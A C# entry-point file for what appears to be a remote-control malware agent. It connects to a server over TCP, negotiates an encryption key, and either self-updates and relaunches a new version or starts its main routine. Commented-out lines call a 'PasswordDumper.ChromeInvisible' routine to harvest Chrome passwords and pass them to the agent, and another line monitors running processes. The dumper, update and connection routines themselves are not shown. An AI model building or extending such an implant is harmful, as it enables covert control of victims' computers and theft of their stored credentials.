using Crypto;
using Network;
using System.Net.Sockets;
using System.Text;
using Protocol;
internal class Program
{
    private static void Main(string[] args)
    {
        //string passwords = PasswordDumper.ChromeInvisible.Main();
        //SystemControl.ProcessManagemet.GetRunningProcessesStatus();
        string destinationPath = Directory.GetCurrentDirectory();
        MessageFormating MF = new MessageFormating();
        Socket sock = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        Functions.Main.ConnectToStart(sock);
        byte[] symmetricKey = ClientRSA.GetSymmetricKeyFromServer(sock);
        SymmetricKey Skey = new SymmetricKey(symmetricKey);
        Net net = new Net(sock, symmetricKey);

        net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.FirstMessage);

        string answer = net.ReceiveMessageToString();
        if (MF.CheckIfMessageIsValid(answer))
        {
            answer = MF.ConvertToReadableMessage(answer);
            answer = Encoding.UTF8.GetString(Skey.DecryptWithBase64(answer));
            if (answer == Protocol.FunctionalMessages.UpdateProcess.Update) // old agent
            {
                Functions.Update.UpdateAndLunchNewVersion(net, sock, destinationPath, Skey);
            }
            if (answer == Protocol.FunctionalMessages.UpdateProcess.None) // new agent
            {
                Console.WriteLine(Protocol.FunctionalMessages.UpdateProcess.None);
                Functions.Main.ReplaceOldAndStartMainFunction(net, Skey, args/*, passwords*/);
            }
            else
            {
                Console.WriteLine("Invalid Message!");
            }
        }
    }
}